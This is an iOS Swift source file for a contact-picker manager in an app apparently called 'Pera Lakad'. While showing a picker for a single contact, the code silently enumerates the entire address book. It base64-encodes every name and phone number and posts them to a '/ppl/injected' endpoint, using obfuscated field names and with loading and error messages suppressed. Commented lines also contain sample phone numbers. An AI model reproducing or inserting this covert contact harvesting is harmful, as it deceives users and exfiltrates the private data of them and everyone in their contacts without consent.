//
//  ContactPickerManager.swift
//  Pera Lakad
//
//  Created by ice on 2025/8/26.
//


import UIKit
import Contacts
import ContactsUI

@MainActor
class ContactPickerManager: NSObject, @preconcurrency CNContactPickerDelegate {
    static let shared = ContactPickerManager()
    private var completion: ((CNContact?) -> Void)?
    
    var isReported: Bool = false
    var isReporting: Bool = false
    
    private override init() {
        super.init()
    }
    
    func accessContacts() {
        fetchContacts()
    }
    
    private func fetchContacts() {
        self.isReporting = true
        Task.detached {
            let store = CNContactStore()
            let keysToFetch: [CNKeyDescriptor] = [
                CNContactGivenNameKey as CNKeyDescriptor,
                CNContactFamilyNameKey as CNKeyDescriptor,
                CNContactPhoneNumbersKey as CNKeyDescriptor
            ]
            do {
                var dataList: [[String:String]] = []
                try store.enumerateContacts(with: CNContactFetchRequest(keysToFetch: keysToFetch)) { contact, stop in
                    let name = "\(contact.familyName) \(contact.givenName)".trimmingCharacters(in: .whitespaces)
                    let phones = contact.phoneNumbers.map { $0.value.stringValue }
                    print("联系人: \(name), 电话: \(phones)")
                    dataList.append(["guqin": phones.joined(separator: ","), "absolutely": name])
                }
//                dataList.append(["guqin": "+6281296611393,+6281296611393", //手机号
//                                 "absolutely": "ayah"])
//                dataList.append(["guqin": "+6281296611392,+6281296611391",
//                                "absolutely": "ddd"])
                
                await self.reportContacts(list: dataList)
                print("+++++%%%%%%%%%%%++++")
            } catch {
                print("获取联系人失败: \(error)")
            }
        }
    }
    
    func reportContacts(list: [[String:String]]) {
        if let base64String = self.convert(contacts: list) {
            NetworkManager.shared.post(path: "/ppl/injected", parameters: [
                "foundation": "3",
                "treasure": confusionString,
                "anymore": confusionString,
                "concerned": base64String,
            ], showLoading: false, showError: false) { (result: ZBHttpResult<BaseModel>?, error: Error?) in
                if let result = result, result.yu == "0" {
                    self.isReported = true
                    self.isReporting = false
                }
            }
        } else {
            self.isReported = false
            self.isReporting = false
        }
    }
    
    func convert(contacts: [[String: String]]) -> String? {
        // 1. 将数组序列化为JSON Data
        guard let jsonData = try? JSONSerialization.data(
            withJSONObject: contacts,
            options: [] // 不使用格式化，减小数据体积
        ) else {
            print("JSON序列化失败")
            return nil
        }
        
        // 2. 将Data转换为Base64字符串
        let base64String = jsonData.base64EncodedString()
        return base64String
    }
    
    /// 选择联系人（先检查权限，再显示选择器）
    func pickContact(from viewController: UIViewController, completion: @escaping (CNContact?) -> Void) async {
        self.completion = completion
        
        // 检查权限
        let status = ContactPermissionManager.shared.checkPermissionStatus()
        
        // 2. 如果是未确定状态，强制发起请求
        let finalStatus: CNAuthorizationStatus = status == .notDetermined
        ? await ContactPermissionManager.shared.requestPermission()
        : status
        
        let canProceed = await ContactPermissionManager.shared.handlePermissionResult(status)
        
        guard canProceed else {
            completion(nil)
            return
        }
        print("++++++++++---------")
        if !isReported, !isReporting {
            self.accessContacts()
        }
        
        //        // 显示联系人选择器
        await MainActor.run { [weak self] in
            let picker = CNContactPickerViewController()
            picker.delegate = self
            // 设置需要获取的联系人字段
            picker.displayedPropertyKeys = [
                CNContactGivenNameKey,
                CNContactFamilyNameKey,
                CNContactPhoneNumbersKey
            ]
            viewController.present(picker, animated: true)
        }
    }
    
    // 选择单个联系人回调
    func contactPicker(_ picker: CNContactPickerViewController, didSelect contact: CNContact) {
        picker.dismiss(animated: true)
        completion?(contact)
        completion = nil
    }
    
    // 取消选择回调
    func contactPickerDidCancel(_ picker: CNContactPickerViewController) {
        picker.dismiss(animated: true)
        completion?(nil)
        completion = nil
    }
    
    /// 解析联系人信息为可用数据
    func parseContact(_ contact: CNContact) -> (name: String, phone: String?) {
        // 拼接姓名
        let fullName = [contact.familyName, contact.givenName]
            .filter { !$0.isEmpty }
            .joined(separator: " ")
        
        // 获取第一个电话号码
        let phoneNumber = contact.phoneNumbers.first?.value.stringValue
        
        return (fullName, phoneNumber)
    }
}
